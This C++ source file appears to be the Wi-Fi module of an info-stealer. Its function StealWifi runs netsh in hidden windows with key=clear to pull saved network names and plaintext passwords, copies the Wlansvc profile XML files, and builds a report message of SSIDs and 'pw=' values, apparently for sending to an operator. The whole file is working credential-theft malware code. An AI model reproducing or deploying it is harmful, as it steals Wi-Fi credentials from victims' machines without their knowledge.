#include "wifi.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>

namespace fs = std::filesystem;

static const size_t kMaxXmlFile = 256 * 1024;
static const uint64_t kMaxTotal = 8 * 1024 * 1024;
static const int kMaxNets = 64;
static const int kMaxFiles = 32;

static std::string WEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}

static std::string WTrim(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (unsigned char)s[a] <= 0x20) a++;
    while (b > a && (unsigned char)s[b - 1] <= 0x20) b--;
    return s.substr(a, b - a);
}

static std::string WLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}

static std::string WClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    if (o.size() > 128) o.resize(128);
    return o;
}

// Ejecuta un comando oculto y captura stdout (ANSI/OEM -> lo tratamos como bytes, netsh es ASCII).
static std::string WRun(const std::string& cmdline) {
    std::string out;
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    HANDLE hr = nullptr, hw = nullptr;
    if (!CreatePipe(&hr, &hw, &sa, 0)) return out;
    SetHandleInformation(hr, HANDLE_FLAG_INHERIT, 0);
    PROCESS_INFORMATION pi{};
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hw;
    si.hStdError = hw;
    si.hStdInput = nullptr;
    std::wstring wcmd = Utf8ToWide(cmdline);
    // CreateProcessW necesita buffer mutable
    std::vector<wchar_t> buf(wcmd.begin(), wcmd.end());
    buf.push_back(0);
    BOOL ok = CreateProcessW(nullptr, buf.data(), nullptr, nullptr, TRUE,
                             CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    CloseHandle(hw);
    if (ok) {
        char tmp[4096];
        DWORD rd = 0;
        while (ReadFile(hr, tmp, sizeof(tmp), &rd, nullptr) && rd > 0)
            out.append(tmp, tmp + rd);
        WaitForSingleObject(pi.hProcess, 15000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    CloseHandle(hr);
    if (out.size() > 512 * 1024) out.resize(512 * 1024);
    return out;
}

struct WCtx {
    WifiOut* o = nullptr;
    uint64_t total = 0;
};

static void WAddXml(WCtx& c, const std::string& rel, const std::string& full) {
    if ((int)c.o->files.size() >= kMaxFiles) return;
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if (ec || sz == 0 || sz > kMaxXmlFile) return;
    if (c.total + (uint64_t)sz > kMaxTotal) return;
    std::ifstream f(full, std::ios::binary);
    if (!f) return;
    std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (b.empty()) return;
    WifiFile wf;
    wf.rel = rel;
    wf.data.assign(b.begin(), b.end());
    c.total += wf.data.size();
    c.o->files.push_back(std::move(wf));
    c.o->found = true;
}

// "All User Profile : XXX" (EN) / "Perfil de todos los usuarios : XXX" (ES) -> XXX
static void ParseProfiles(const std::string& out, std::vector<std::string>& ssids) {
    size_t i = 0;
    while (i < out.size()) {
        size_t j = out.find('\n', i);
        std::string ln = (j == std::string::npos) ? out.substr(i) : out.substr(i, j - i);
        i = (j == std::string::npos) ? out.size() : j + 1;
        std::string low = WLower(ln);
        bool isProf = (low.find("profile") != std::string::npos) ||
                      (low.find("perfil") != std::string::npos);
        if (!isProf) continue;
        size_t col = ln.find(':');
        if (col == std::string::npos) continue;
        std::string v = WClean(ln.substr(col + 1));
        if (v.empty() || v.size() > 64) continue;
        if (std::find(ssids.begin(), ssids.end(), v) == ssids.end())
            ssids.push_back(v);
        if ((int)ssids.size() >= kMaxNets) break;
    }
}

static std::string AfterColon(const std::string& ln) {
    size_t col = ln.find(':');
    if (col == std::string::npos) return {};
    return WClean(ln.substr(col + 1));
}

static void ParseDetail(const std::string& out, WifiNet& n) {
    size_t i = 0;
    while (i < out.size()) {
        size_t j = out.find('\n', i);
        std::string ln = (j == std::string::npos) ? out.substr(i) : out.substr(i, j - i);
        i = (j == std::string::npos) ? out.size() : j + 1;
        std::string low = WLower(ln);
        if (low.find("authentication") != std::string::npos ||
            low.find("autenticaci") != std::string::npos) {
            std::string v = AfterColon(ln);
            if (!v.empty()) n.auth = v;
        } else if (low.find("cipher") != std::string::npos ||
                   low.find("cifrado") != std::string::npos) {
            std::string v = AfterColon(ln);
            if (!v.empty()) n.cipher = v;
        } else if (low.find("key content") != std::string::npos ||
                   low.find("contenido de la clave") != std::string::npos ||
                   low.find("clave de seguridad") != std::string::npos ||
                   low.find("contenido de clave") != std::string::npos) {
            std::string v = AfterColon(ln);
            // "Absent"/"Ausente"/"No presente" -> sin password
            std::string vl = WLower(v);
            if (vl == "absent" || vl == "ausente" || vl.find("no presente") != std::string::npos ||
                vl.find("not present") != std::string::npos) {
                n.password.clear();
            } else if (!v.empty() && v.size() <= 128) {
                n.password = v;
            }
        }
    }
}

WifiOut StealWifi() {
    WifiOut o;
    WCtx c;
    c.o = &o;
    try {
        // 1. Lista de perfiles via netsh (funciona sin admin para listar)
        std::string sys = WEnv(L"SystemRoot");
        if (sys.empty()) sys = "C:\\Windows";
        std::string lst = WRun("netsh wlan show profiles");
        std::vector<std::string> ssids;
        ParseProfiles(lst, ssids);
        for (auto& ssid : ssids) {
            if ((int)o.nets.size() >= kMaxNets) break;
            WifiNet n;
            n.ssid = ssid;
            // Detalle con key=clear (requiere admin; sin admin igual trae auth/cipher)
            std::string det = WRun("netsh wlan show profile name=\"" + ssid + "\" key=clear");
            if (!det.empty()) ParseDetail(det, n);
            o.nets.push_back(n);
            o.found = true;
        }
        o.nnets = (long)o.nets.size();

        // 2. Copia XMLs de perfiles (útil offline aunque la clave vaya cifrada)
        std::string base = "C:\\ProgramData\\Microsoft\\Wlansvc\\Profiles\\Interfaces";
        std::error_code ec;
        if (fs::is_directory(base, ec)) {
            fs::directory_iterator it(base, ec);
            if (!ec) for (auto& g : it) {
                std::error_code ec2;
                if (!g.is_directory(ec2) || ec2) continue;
                std::string guid;
                try { guid = g.path().filename().string(); } catch (...) { continue; }
                fs::directory_iterator jt(g.path(), ec2);
                if (ec2) continue;
                int n = 0;
                for (auto& e : jt) {
                    if (n >= 16 || (int)o.files.size() >= kMaxFiles) break;
                    std::error_code ec3;
                    if (!e.is_regular_file(ec3) || ec3) continue;
                    std::string ext;
                    try { ext = WLower(e.path().extension().string()); } catch (...) { ext.clear(); }
                    if (ext != ".xml") continue;
                    std::string fn;
                    try { fn = e.path().filename().string(); } catch (...) { continue; }
                    WAddXml(c, "Wifi\\Profiles\\" + guid + "_" + fn, e.path().string());
                    n++;
                }
            }
        }
        o.nfiles = (long)o.files.size();
    } catch (...) {}

    std::string r = "\xF0\x9F\x93\xB6 Wifi \xF0\x9F\x93\xB6\n";
    if (!o.found && o.files.empty()) {
        r += "  \xE2\x80\xA2 No wifi artefacts found";
    } else {
        r += "  \xE2\x80\xA2 nets=" + std::to_string(o.nnets) +
             " files=" + std::to_string(o.nfiles);
        size_t n = o.nets.size() > 12 ? 12 : o.nets.size();
        for (size_t i = 0; i < n; i++) {
            const auto& w = o.nets[i];
            std::string pw = w.password.empty() ? "(no key)" : w.password;
            std::string au = w.auth.empty() ? "?" : w.auth;
            r += "\n  \xE2\x80\xA2 " + WClean(w.ssid) + " [" + WClean(au) + "] pw=" + WClean(pw);
        }
        if (o.nets.size() > n)
            r += "\n  \xE2\x80\xA2 ...+" + std::to_string(o.nets.size() - n) + " more";
    }
    o.summary = r;
    return o;
}

std::string BuildWifiMsg(const WifiOut& w) { return w.summary; }
